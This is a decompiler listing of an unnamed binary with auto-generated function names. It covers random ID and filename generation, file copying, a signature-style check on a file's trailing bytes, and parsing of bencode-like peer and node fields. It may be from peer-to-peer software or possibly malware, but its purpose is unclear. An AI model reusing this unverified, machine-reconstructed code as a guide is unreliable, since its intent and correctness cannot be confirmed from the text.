        iVar1 = FUN_000318a0(DAT_00016ee8,DAT_00016eec,DAT_00016ef0,param_1,0);
        if (iVar1 != -1) {
          return 0;
        }
      }
      else {
        FUN_00032800(local_24);
        for (iVar4 = 0;
            (iVar3 = FUN_000329b0(local_28,param_3 + iVar4,param_4), 0 < iVar3 && (param_4 < iVar4))
            ; iVar4 = iVar4 + iVar3) {
        }
        FUN_00032800(local_28);
        while (iVar4 = FUN_00028d0c(iVar2,0,1), iVar4 == 0) {
          iVar4 = FUN_00028b7c();
          if (param_2 <= iVar4 - iVar1) {
            FUN_0002871c(iVar2 + 1,9);
            FUN_0002871c(iVar2,9);
          }
        }
      }
    }
  }
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_00016ef4 @ 00016ef4
// ---------------------------------------------------------

void FUN_00016ef4(void)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  int iVar3;
  undefined4 local_14 [2];
  
  iVar3 = FUN_00032890(DAT_00016f9c,0);
  if ((iVar3 == -1) && (iVar3 = FUN_00032890(DAT_00016fa4,0), iVar3 == -1)) {
    FUN_00028b7c(0);
    FUN_000311bc();
    uVar2 = FUN_00030fa0();
    puVar1 = DAT_00016fa0;
    *DAT_00016fa0 = uVar2;
    iVar3 = 1;
    do {
      uVar2 = FUN_00030fa0();
      puVar1[iVar3] = uVar2;
      iVar3 = iVar3 + 1;
    } while (iVar3 != 0x14);
  }
  else {
    FUN_000329b0(iVar3,DAT_00016fa0,0x14);
    FUN_000329b0(iVar3,local_14,4);
    FUN_000311bc(local_14[0]);
    FUN_00032800(iVar3);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00016fa8 @ 00016fa8
// ---------------------------------------------------------

void FUN_00016fa8(undefined4 param_1,undefined4 param_2,int param_3)

{
  undefined4 *puVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  int iVar5;
  undefined4 uVar6;
  
  iVar2 = FUN_00028494(DAT_00017084,2);
  iVar5 = DAT_0001708c;
  puVar1 = DAT_00017088;
  FUN_0000f4fc(*DAT_00017088);
  FUN_0002c8a0(iVar5,0,100);
  uVar6 = *puVar1;
  uVar3 = FUN_00027bb4(uVar6);
  thunk_FUN_00036770(iVar5,uVar6,uVar3);
  iVar4 = FUN_00027bb4(*puVar1);
  thunk_FUN_00036770(iVar4 + iVar5,DAT_00017090,8);
  if (iVar2 == 0 || param_3 == 1) {
    iVar5 = FUN_000296c0(DAT_00017090,DAT_00017094);
  }
  else {
    iVar5 = FUN_000296c0(iVar5,DAT_00017094);
  }
  if (iVar5 != 0) {
    FUN_000299f4(iVar5,DAT_00017098,param_1,DAT_0001709c,param_2);
    FUN_00029390(iVar5);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000170a0 @ 000170a0
// ---------------------------------------------------------

void FUN_000170a0(undefined4 param_1,int param_2,int param_3)

{
  undefined4 *puVar1;
  uint uVar2;
  undefined4 uVar3;
  int iVar4;
  int iVar5;
  undefined4 uVar6;
  uint uVar7;
  
  uVar2 = FUN_00028494(DAT_000171c0,2);
  iVar5 = DAT_000171c8;
  puVar1 = DAT_000171c4;
  uVar7 = 1 - uVar2;
  if (1 < uVar2) {
    uVar7 = 0;
  }
  FUN_0000f4fc(*DAT_000171c4);
  FUN_0002c8a0(iVar5,0,100);
  uVar6 = *puVar1;
  uVar3 = FUN_00027bb4(uVar6);
  thunk_FUN_00036770(iVar5,uVar6,uVar3);
  iVar4 = FUN_00027bb4(*puVar1);
  thunk_FUN_00036770(iVar4 + iVar5,DAT_000171cc,6);
  if (param_3 == 0) {
    if (param_2 == 1) {
      uVar7 = uVar7 | 1;
    }
    if (uVar7 == 0) {
      iVar5 = FUN_000296c0(iVar5,DAT_000171d0);
    }
    else {
      iVar5 = FUN_000296c0(DAT_000171cc,DAT_000171d0);
    }
  }
  else {
    if (param_2 == 1) {
      uVar7 = uVar7 | 1;
    }
    if (uVar7 == 0) {
      iVar5 = FUN_000296c0(iVar5,DAT_000171d4);
    }
    else {
      iVar5 = FUN_000296c0(DAT_000171cc,DAT_000171d4);
    }
  }
  if (iVar5 != 0) {
    FUN_000299f4(iVar5,DAT_000171d8,param_1,DAT_000171dc);
    FUN_00029390(iVar5);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000171e0 @ 000171e0
// ---------------------------------------------------------

int FUN_000171e0(int param_1,undefined4 param_2,char *param_3,undefined4 param_4)

{
  int iVar1;
  char cVar2;
  char cVar3;
  undefined4 uVar4;
  int local_20;
  undefined4 *local_1c;
  undefined4 local_4;
  
  cVar2 = *param_3;
  local_1c = &local_4;
  local_20 = 0;
  if (cVar2 != '\0') {
    cVar3 = '\0';
    local_4 = param_4;
    do {
      while (cVar3 != '%') {
        if ((cVar2 != '%') && (iVar1 = FUN_00014ff8(param_1,param_2,&local_20,cVar2), iVar1 < 0)) {
          return -1;
        }
LAB_00017228:
        cVar3 = *param_3;
        param_3 = param_3 + 1;
        cVar2 = *param_3;
        if (cVar2 == '\0') goto LAB_00017280;
      }
      if (cVar2 == 'd') {
        uVar4 = *local_1c;
        local_1c = local_1c + 1;
        FUN_0001501c(param_1,param_2,&local_20,uVar4);
        goto LAB_00017228;
      }
      if (cVar2 != 's') goto LAB_00017228;
      uVar4 = *local_1c;
      local_1c = local_1c + 1;
      FUN_00015100(param_1,param_2,&local_20,uVar4);
      cVar3 = *param_3;
      param_3 = param_3 + 1;
      cVar2 = *param_3;
    } while (cVar2 != '\0');
  }
LAB_00017280:
  *(undefined1 *)(param_1 + local_20) = 0;
  return local_20;
}

// ---------------------------------------------------------
// Function: FUN_000172e8 @ 000172e8
// ---------------------------------------------------------

void FUN_000172e8(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined4 uStack_c;
  undefined4 uStack_8;
  undefined4 uStack_4;
  
  uVar1 = DAT_00017328;
  uStack_c = param_2;
  uStack_8 = param_3;
  uStack_4 = param_4;
  FUN_000299d0(DAT_00017328,param_1,&uStack_c);
  FUN_0003377c(uVar1);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001732c @ 0001732c
// ---------------------------------------------------------

void FUN_0001732c(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  undefined4 uVar5;
  undefined4 *puVar6;
  undefined1 auStack_f2 [80];
  undefined1 auStack_a2 [80];
  undefined1 auStack_52 [50];
  
  iVar1 = FUN_00028494(DAT_000177b4,0);
  puVar6 = DAT_000177b8;
  if (iVar1 == 0) {
    iVar1 = FUN_00028494(DAT_000177d8,2);
    if (iVar1 == 0) {
      FUN_000326a8(3);
      FUN_00016518(DAT_000177b4,20000);
      puVar6 = DAT_000177b8;
    }
    else {
      FUN_0003377c(DAT_000177dc);
      FUN_000326a8(3);
      FUN_00016518(DAT_000177b4,20000);
      iVar1 = FUN_00028494(DAT_000177e0,0);
      if (iVar1 == 0) {
        iVar1 = FUN_00028494(DAT_000177e4,0);
        puVar6 = DAT_000177b8;
        if (iVar1 != 0) {
          FUN_00028754(DAT_000177e4,*DAT_000177b8);
        }
        iVar1 = FUN_00028494(DAT_000177c4,0);
        if (iVar1 != 0) {
          FUN_00028754(DAT_000177c4,*puVar6);
        }
        iVar1 = FUN_00028494(DAT_000177e8,0);
        if (iVar1 != 0) {
          FUN_00028754(DAT_000177e8,*puVar6);
        }
        iVar1 = FUN_00028494(DAT_000177ec,0);
        if (iVar1 != 0) {
          FUN_00028754(DAT_000177ec,*puVar6);
        }
      }
      else {
        iVar1 = FUN_00028494(DAT_000177f4,0);
        puVar6 = DAT_000177b8;
        if (iVar1 != 0) {
          FUN_00028754(DAT_000177f4,*DAT_000177b8);
        }
        iVar1 = FUN_00028494(DAT_000177cc,0);
        if (iVar1 != 0) {
          FUN_00028754(DAT_000177cc,*puVar6);
        }
        iVar1 = FUN_00028494(DAT_000177f8,0);
        if (iVar1 != 0) {
          FUN_00028754(DAT_000177f8,*puVar6);
        }
        iVar1 = FUN_00028494(DAT_000177fc,0);
        if (iVar1 != 0) {
          FUN_00028754(DAT_000177fc,*puVar6);
        }
      }
      FUN_0003377c(DAT_000177dc);
    }
  }
  FUN_00028bf4(DAT_000177bc);
  FUN_00028bf4(DAT_000177c0);
  FUN_0002c8a0(auStack_f2,0,0x50);
  thunk_FUN_00036770(auStack_f2,DAT_000177bc,0xd);
  FUN_0002c8a0(auStack_a2,0,0x50);
  thunk_FUN_00036770(auStack_a2,DAT_000177c0,0x10);
  iVar1 = FUN_00015d24();
  if ((iVar1 == 0) && (iVar1 = FUN_000168d0(param_1,auStack_f2), iVar1 == 1)) {
    FUN_0002850c(auStack_f2,*puVar6);
  }
  else {
    iVar1 = FUN_00015d24();
    if ((iVar1 != 0) || (iVar1 = FUN_000168d0(param_1,auStack_a2), iVar1 != 1)) {
      iVar1 = 8;
      do {
        FUN_0002c8a0(auStack_52,0,0x32);
        iVar2 = FUN_00016674(auStack_52,DAT_000177c8,iVar1);
        iVar3 = FUN_0002ce60(auStack_52,DAT_000177b4);
        if (iVar3 != 0) {
          iVar3 = FUN_00028494(DAT_000177cc);
          if (iVar3 == 0) {
            FUN_0002c8a0(auStack_52,0,0x32);
            thunk_FUN_00036770(auStack_52,DAT_000177cc,0xc);
            iVar3 = FUN_00028494(DAT_000177c4,0);
          }
          else {
            iVar3 = FUN_00028494(DAT_000177c4,0);
          }
          if (iVar3 == 0) {
            FUN_0002c8a0(auStack_52,0,0x32);
            thunk_FUN_00036770(auStack_52,DAT_000177c4,0x12);
          }
        }
        if ((iVar2 == 1) && (uVar4 = FUN_0002c960(auStack_52), 1 < uVar4)) {
          FUN_0002c8a0(auStack_f2,0,0x50);
          uVar5 = FUN_0002c960(auStack_52);
          thunk_FUN_00036770(auStack_f2,auStack_52,uVar5);
          iVar2 = FUN_0002c960(auStack_52);
          thunk_FUN_00036770(auStack_f2 + iVar2,DAT_000177d0,9);
          FUN_0002c8a0(auStack_a2,0,0x50);
          uVar5 = FUN_0002c960(auStack_52);
          thunk_FUN_00036770(auStack_a2,auStack_52,uVar5);
          iVar2 = FUN_0002c960(auStack_52);
          thunk_FUN_00036770(auStack_a2 + iVar2,DAT_000177d4,0xc);
          FUN_00028bf4(auStack_f2);
          FUN_00028bf4(auStack_a2);
          iVar2 = FUN_000168d0(param_1,auStack_a2);
          if (iVar2 == 1) break;
        }
        iVar1 = iVar1 + -1;
      } while (iVar1 != 0);
    }
    FUN_0002850c(auStack_a2,*puVar6);
    iVar1 = FUN_0002890c(auStack_a2,auStack_f2);
    if (iVar1 == -1) {
      FUN_000172e8(DAT_000177f0,auStack_a2,auStack_f2);
    }
  }
  FUN_0001697c(auStack_f2);
  FUN_00015dc4(auStack_f2);
  iVar1 = FUN_00028494(DAT_000177b4,0);
  if (iVar1 != 0) {
    FUN_00016b00(auStack_f2);
  }
  iVar1 = FUN_00028494(DAT_000177b4,0);
  if (iVar1 != 0) {
    FUN_0001631c(auStack_f2);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00017800 @ 00017800
// ---------------------------------------------------------

undefined4 FUN_00017800(undefined4 param_1)

{
  undefined4 uVar1;
  
  FUN_000296e0(param_1,0,2);
  uVar1 = FUN_00029704(param_1);
  FUN_000296e0(param_1,0,0);
  return uVar1;
}

// ---------------------------------------------------------
// Function: FUN_00017844 @ 00017844
// ---------------------------------------------------------

undefined4 FUN_00017844(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  undefined1 auStack_49 [53];
  
  thunk_FUN_00036770(auStack_49,DAT_00017900,0x31);
  FUN_000151cc(auStack_49,0x31);
  iVar1 = FUN_000296c0(param_1,DAT_00017904);
  if (iVar1 == 0) {
    uVar4 = 0xffffffff;
  }
  else {
    iVar2 = FUN_00017800();
    iVar3 = FUN_0002f808();
    FUN_0002bb6c(iVar3,iVar2,1,iVar1);
    thunk_FUN_00036770(DAT_00017908,iVar3 + iVar2 + -0x60,0x60);
    FUN_0002128c(iVar3,iVar2 + -0x60,DAT_0001790c);
    uVar4 = FUN_00012c74(auStack_49,DAT_0001790c,DAT_00017908);
    FUN_00029390(iVar1);
    FUN_000308a4(iVar3);
  }
  return uVar4;
}

// ---------------------------------------------------------
// Function: FUN_00017910 @ 00017910
// ---------------------------------------------------------

undefined4 FUN_00017910(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  int iVar3;
  uint uVar4;
  undefined4 uVar5;
  undefined4 uVar6;
  undefined1 *local_4da8;
  undefined1 *puStack_4da4;
  undefined4 uStack_4da0;
  undefined4 local_4d9c;
  undefined1 *puStack_1b0;
  undefined4 local_1a4;
  undefined1 auStack_19e [128];
  undefined1 auStack_11e [64];
  undefined1 auStack_de [64];
  undefined1 auStack_9e [64];
  undefined1 auStack_5e [50];
  undefined1 auStack_2c [8];
  
  local_1a4 = param_3;
  FUN_0002c8a0(auStack_9e,0,0x40);
  puVar1 = DAT_00017bbc;
  FUN_0002c8a0(auStack_de,0,0x40);
  FUN_0002c8a0(auStack_11e,0,0x40);
  uVar5 = *puVar1;
  iVar3 = FUN_0002c960(uVar5);
  puVar2 = DAT_00017bc0;
  thunk_FUN_00036770(auStack_9e,uVar5,iVar3);
  thunk_FUN_00036770(auStack_9e + iVar3,DAT_00017bc4,2);
  uVar6 = *puVar2;
  uVar5 = FUN_0002c960(uVar6);
  thunk_FUN_00036770(auStack_9e + iVar3 + 2,uVar6,uVar5);
  local_4da8 = auStack_2c;
  iVar3 = FUN_0000f998(param_1,param_2,DAT_00017bc8,DAT_00017bcc);
  if ((iVar3 != 0) && (uVar4 = FUN_0002c960(auStack_9e), 5 < uVar4)) {
    FUN_00028bf4(auStack_9e);
    FUN_0002c8a0(auStack_19e,0,0x80);
    FUN_00027cc8(auStack_19e,iVar3);
    iVar3 = FUN_0002c960(iVar3);
    uVar6 = *puVar2;
    uVar5 = FUN_0002c960(uVar6);
    thunk_FUN_00036770(auStack_19e + iVar3,uVar6,uVar5);
    iVar3 = FUN_00011620(auStack_19e,auStack_9e);
    if ((iVar3 == 1) && (iVar3 = FUN_00017844(auStack_9e), iVar3 == 1)) {
      uVar6 = *puVar1;
      uVar5 = FUN_0002c960(uVar6);
      thunk_FUN_00036770(auStack_de,uVar6,uVar5);
      uVar6 = *puVar1;
      uVar5 = FUN_0002c960(uVar6);
      thunk_FUN_00036770(auStack_11e,uVar6,uVar5);
      iVar3 = FUN_0002c960(*puVar1);
      thunk_FUN_00036770(auStack_de + iVar3,DAT_00017bd0,0xe);
      iVar3 = FUN_0002c960(*puVar1);
      puVar1 = DAT_00017bd4;
      thunk_FUN_00036770(auStack_11e + iVar3,DAT_00017bd8,8);
      puVar2 = DAT_00017bdc;
      puStack_1b0 = auStack_de;
      thunk_FUN_00036770(&local_4da8,puVar1 + 4,0x4bf8);
      FUN_00016804(*puVar1,puVar1[1],puVar1[2],puVar1[3]);
      puStack_1b0 = auStack_11e;
      thunk_FUN_00036770(&local_4da8,puVar2 + 4,0x4bf8);
      FUN_00016804(*puVar2,puVar2[1],puVar2[2],puVar2[3]);
      FUN_0002850c(auStack_9e,local_1a4);
      FUN_00015734(DAT_00017be0,auStack_5e,0x14);
      local_4da8 = auStack_de;
      uStack_4da0 = *DAT_00017be8;
      local_4d9c = DAT_00017bec;
      puStack_4da4 = auStack_11e;
      FUN_000172e8(DAT_00017bf0,auStack_9e,*DAT_00017be4,auStack_5e);
    }
  }
  return 1;
}

// ---------------------------------------------------------
// Function: FUN_00017bf4 @ 00017bf4
// ---------------------------------------------------------

undefined4 FUN_00017bf4(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  undefined4 uVar5;
  undefined4 uVar6;
  undefined4 uVar7;
  undefined1 *puVar8;
  undefined1 auStack_16b [255];
  undefined1 auStack_6c [4];
  char acStack_68 [60];
  undefined1 auStack_2c [8];
  
  FUN_0002c8a0(auStack_6c,0,0x40);
  FUN_0002c8a0(auStack_16b,0,0xff);
  uVar5 = *DAT_00017e74;
  iVar1 = FUN_0002c960(uVar5);
  puVar8 = auStack_6c + iVar1;
  thunk_FUN_00036770(auStack_6c,uVar5,iVar1);
  thunk_FUN_00036770(puVar8,DAT_00017e78,4);
  iVar2 = FUN_00030fa0();
  acStack_68[iVar1] =
       (char)iVar2 +
       ((char)(int)((longlong)DAT_00017e7c * (longlong)iVar2 >> 0x23) - (char)(iVar2 >> 0x1f)) *
       -0x1a + 'a';
  iVar2 = 1;
  do {
    iVar3 = FUN_00030fa0();
    iVar2 = iVar2 + 1;
    puVar8[5] = (char)iVar3 +
                ((char)(int)((longlong)DAT_00017e7c * (longlong)iVar3 >> 0x23) -
                (char)(iVar3 >> 0x1f)) * -0x1a + 'a';
    puVar8 = puVar8 + 1;
  } while (iVar2 != 3);
  uVar6 = *DAT_00017e80;
  uVar5 = FUN_0002c960(uVar6);
  thunk_FUN_00036770(acStack_68 + iVar1 + 3,uVar6,uVar5);
  iVar2 = FUN_0000f998(param_1,param_2,DAT_00017e84,DAT_00017e88,auStack_2c);
  iVar3 = FUN_00030fa0();
  if (iVar2 != 0) {
    acStack_68[iVar1 + 2] =
         (char)iVar3 +
         ((char)(int)((longlong)DAT_00017e8c * (longlong)iVar3 >> 0x23) - (char)(iVar3 >> 0x1f)) *
         -0x14 + 'a';
    iVar2 = FUN_0002d138(iVar2,DAT_00017e90);
    if (iVar2 != 0) {
      uVar5 = 0;
      do {
        while( true ) {
          acStack_68[iVar1 + 2] = acStack_68[iVar1 + 2] + '\x01';
          uVar4 = FUN_0002c960(auStack_6c);
          if (5 < uVar4) break;
LAB_00017d7c:
          iVar2 = FUN_0002d138(0,DAT_00017e90);
          if (iVar2 == 0) {
            return uVar5;
          }
        }
        FUN_00028bf4(auStack_6c);
        FUN_0002c8a0(auStack_16b,0,0xff);
        FUN_00027cc8(auStack_16b,iVar2);
        iVar2 = FUN_0002c960(iVar2);
        uVar7 = *DAT_00017e80;
        uVar6 = FUN_0002c960(uVar7);
        thunk_FUN_00036770(auStack_16b + iVar2,uVar7,uVar6);
        iVar2 = FUN_00011620(auStack_16b,auStack_6c);
        if (iVar2 != 1) goto LAB_00017d7c;
        iVar2 = FUN_00017844(auStack_6c);
        if (iVar2 == 1) {
          FUN_0002850c(auStack_6c,param_3);
          FUN_000172e8(DAT_00017e94,auStack_6c);
          uVar5 = 1;
          goto LAB_00017d7c;
        }
        FUN_00028bf4();
        iVar2 = FUN_0002d138(0,DAT_00017e90);
        if (iVar2 == 0) {
          return uVar5;
        }
      } while( true );
    }
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00017e98 @ 00017e98
// ---------------------------------------------------------

undefined4
FUN_00017e98(int param_1,int param_2,undefined1 *param_3,undefined4 param_4,int param_5,int *param_6
            ,int param_7,int param_8,int param_9,undefined2 *param_10,int param_11,int *param_12,
            undefined4 param_13,int *param_14,undefined4 param_15,int *param_16,int param_17,
            int *param_18,int param_19,int *param_20,uint *param_21)

{
  int iVar1;
  int iVar2;
  char *pcVar3;
  uint uVar4;
  byte *pbVar5;
  int iVar6;
  byte *pbVar7;
  byte *pbVar8;
  int local_34;
  char *local_2c [2];
  
  pbVar8 = (byte *)(param_1 + param_2);
  if (*(char *)(param_1 + param_2) == '\0') {
    if (param_3 != (undefined1 *)0x0) {
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018724,5);
      if (iVar1 == 0) {
        *param_3 = 0;
        param_3[1] = 0;
        param_3[2] = 0;
        param_3[3] = 0;
        param_3[4] = 0;
        param_3[5] = 0;
        param_3[6] = 0;
        param_3[7] = 0;
        param_3[8] = 0;
      }
      else {
        if (pbVar8 < (byte *)(iVar1 + 9)) {
          return 0xffffffff;
        }
        thunk_FUN_00036770(param_3,iVar1,9);
      }
    }
    if ((param_5 != 0) && (iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018728,3), iVar1 != 0)) {
      iVar1 = FUN_000315cc(iVar1 + 3,local_2c,10);
      if ((local_2c[0] == (char *)0x0) ||
         ((iVar1 < 1 || *local_2c[0] != ':' || (*param_6 <= iVar1)))) {
        *param_6 = 0;
      }
      else {
        if (pbVar8 < local_2c[0] + 1 + iVar1) {
          return 0xffffffff;
        }
        thunk_FUN_00036770(param_5,local_2c[0] + 1,iVar1);
        *param_6 = iVar1;
      }
    }
    if (param_7 != 0) {
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_0001872c,7);
      if (iVar1 == 0) {
        FUN_0002c8a0(param_7,0,0x14);
      }
      else {
        if (pbVar8 < (byte *)(iVar1 + 0x1b)) {
          return 0xffffffff;
        }
        thunk_FUN_00036770(param_7,iVar1 + 7,0x14);
      }
    }
    if (param_8 != 0) {
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018730,0xe);
      if (iVar1 == 0) {
        FUN_0002c8a0(param_8,0,0x14);
      }
      else {
        if (pbVar8 < (byte *)(iVar1 + 0x22)) {
          return 0xffffffff;
        }
        thunk_FUN_00036770(param_8,iVar1 + 0xe,0x14);
      }
    }
    if (param_10 != (undefined2 *)0x0) {
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018734,5);
      if ((iVar1 == 0) ||
         (((iVar1 = FUN_000315cc(iVar1 + 5,local_2c,10), local_2c[0] != (char *)0x0 &&
           (0 < iVar1 && *local_2c[0] == 'e')) && (iVar1 < 0x10000)))) {
        *param_10 = (short)iVar1;
      }
      else {
        *param_10 = 0;
      }
    }
    if (param_9 != 0) {
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018738,0xb);
      if (iVar1 == 0) {
        FUN_0002c8a0(param_9,0,0x14);
      }
      else {
        if (pbVar8 < (byte *)(iVar1 + 0x1f)) {
          return 0xffffffff;
        }
        thunk_FUN_00036770(param_9,iVar1 + 0xb,0x14);
      }
    }
    if (param_11 != 0) {
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_0001873c,7);
      if (iVar1 == 0) {
        *param_12 = 0;
      }
      else {
        iVar1 = FUN_000315cc(iVar1 + 7,local_2c,10);
        if (((local_2c[0] == (char *)0x0) || (iVar1 < 1 || *local_2c[0] != ':')) ||
           (*param_12 <= iVar1)) {
          *param_12 = 0;
        }
        else {
          if (pbVar8 < local_2c[0] + 1 + iVar1) {
            return 0xffffffff;
          }
          thunk_FUN_00036770(param_11,local_2c[0] + 1,iVar1);
          *param_12 = iVar1;
        }
      }
    }
    if (param_14 != (int *)0x0) {
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018740,7);
      if (iVar1 == 0) {
        *param_14 = 0;
      }
      else {
        iVar1 = FUN_000315cc(iVar1 + 7,local_2c,10);
        if (((local_2c[0] == (char *)0x0) || (iVar1 < 1 || *local_2c[0] != ':')) ||
           (*param_14 <= iVar1)) {
          *param_14 = 0;
        }
        else {
          if (pbVar8 < local_2c[0] + 1 + iVar1) {
            return 0xffffffff;
          }
          thunk_FUN_00036770(param_13,local_2c[0] + 1,iVar1);
          *param_14 = iVar1;
        }
      }
    }
    if (param_16 != (int *)0x0) {
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018744,8);
      if (iVar1 == 0) {
        *param_16 = 0;
      }
      else {
        iVar1 = FUN_000315cc(iVar1 + 8,local_2c,10);
        if (((local_2c[0] == (char *)0x0) || (iVar1 < 1 || *local_2c[0] != ':')) ||
           (*param_16 <= iVar1)) {
          *param_16 = 0;
        }
        else {
          if (pbVar8 < local_2c[0] + 1 + iVar1) {
            return 0xffffffff;
          }
          thunk_FUN_00036770(param_15,local_2c[0] + 1,iVar1);
          *param_16 = iVar1;
        }
      }
    }
    if (param_18 != (int *)0x0 || param_20 != (int *)0x0) {
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018748,9);
      if (iVar1 == 0) {
        *param_18 = 0;
        *param_20 = 0;
      }
      else {
        local_34 = 0;
        pbVar5 = (byte *)(iVar1 + 9);
        iVar1 = 0;
        while( true ) {
          pbVar7 = pbVar5;
          iVar2 = FUN_000315cc(pbVar7,local_2c,10);
          pcVar3 = local_2c[0] + 1;
          if ((local_2c[0] == (char *)0x0) || (iVar2 < 1 || *local_2c[0] != ':')) break;
          if (pbVar8 < pcVar3 + iVar2) {
            return 0xffffffff;
          }
          if (iVar2 == 6) {
            pbVar5 = pbVar7;
            if (iVar1 + 6 <= *param_18) {
              pbVar5 = (byte *)(local_2c[0] + 7);
              thunk_FUN_00036770(param_17 + iVar1,pcVar3,6);
              iVar1 = iVar1 + 6;
            }
          }
          else {
            pbVar5 = (byte *)(pcVar3 + iVar2);
            if ((iVar2 == 0x12) && (pbVar5 = pbVar7, local_34 + 0x12 <= *param_20)) {
              pbVar5 = (byte *)(local_2c[0] + 0x13);
              thunk_FUN_00036770(param_19 + local_34,pcVar3,0x12);
              local_34 = local_34 + 0x12;
            }
          }
        }
        if (param_18 != (int *)0x0) {
          *param_18 = iVar1;
        }
        if (param_20 != (int *)0x0) {
          *param_20 = local_34;
        }
      }
    }
    if (param_21 != (uint *)0x0) {
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_0001874c,7);
      if (iVar1 == 0) {
        *param_21 = 0xffffffff;
      }
      else {
        *param_21 = 0;
        iVar1 = (7 - param_1) + iVar1;
        uVar4 = (uint)*(byte *)(param_1 + iVar1);
        if ((uVar4 - 0x31 < 9) && (*(char *)(iVar1 + param_1 + 1) == ':')) {
          iVar2 = iVar1 + -0x2e;
          iVar6 = iVar2 + uVar4;
          while (iVar6 < param_2) {
            pbVar5 = (byte *)(param_1 + iVar1);
            if (pbVar8 < pbVar5 + (uVar4 - 0x2e)) {
              return 0xffffffff;
            }
            if (uVar4 == 0x32) {
              iVar1 = FUN_0002c850(pbVar5 + 2,DAT_00018750,2);
              if (iVar1 == 0) {
                *param_21 = *param_21 | 1;
              }
              else {
                iVar1 = FUN_0002c850(pbVar5 + 2,DAT_00018770,2);
                if (iVar1 == 0) {
                  *param_21 = *param_21 | 2;
                }
              }
            }
            iVar1 = iVar2 + (uint)*pbVar5;
            uVar4 = (uint)*(byte *)(param_1 + iVar1);
            iVar2 = iVar1 + -0x2e;
            iVar6 = iVar2 + uVar4;
            if ((8 < uVar4 - 0x31) || (*(char *)(param_1 + 1 + iVar1) != ':')) break;
          }
        }
      }
    }
    iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018754,6);
    if (iVar1 != 0) {
      return 1;
    }
    iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018758,6);
    if (iVar1 != 0) {
      return 0;
    }
    iVar1 = FUN_0000f92c(param_1,param_2,DAT_0001875c,6);
    if (iVar1 == 0) {
      if (param_2 < 100) {
        iVar1 = FUN_00014f94(0,param_1,param_2);
        if ((iVar1 == 0) && (*(char *)(param_1 + 1) == '.')) {
          return 6;
        }
      }
      else {
        iVar1 = FUN_00014f94(0,param_1,param_2);
        if (iVar1 == 0) {
          return 7;
        }
      }
    }
    else {
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018760,9);
      if (iVar1 != 0) {
        return 2;
      }
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018764,0xe);
      if (iVar1 != 0) {
        return 3;
      }
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_00018768,0xe);
      if (iVar1 != 0) {
        return 4;
      }
      iVar1 = FUN_0000f92c(param_1,param_2,DAT_0001876c,0x13);
      if (iVar1 != 0) {
        return 5;
      }
    }
  }
  return 0xffffffff;
}

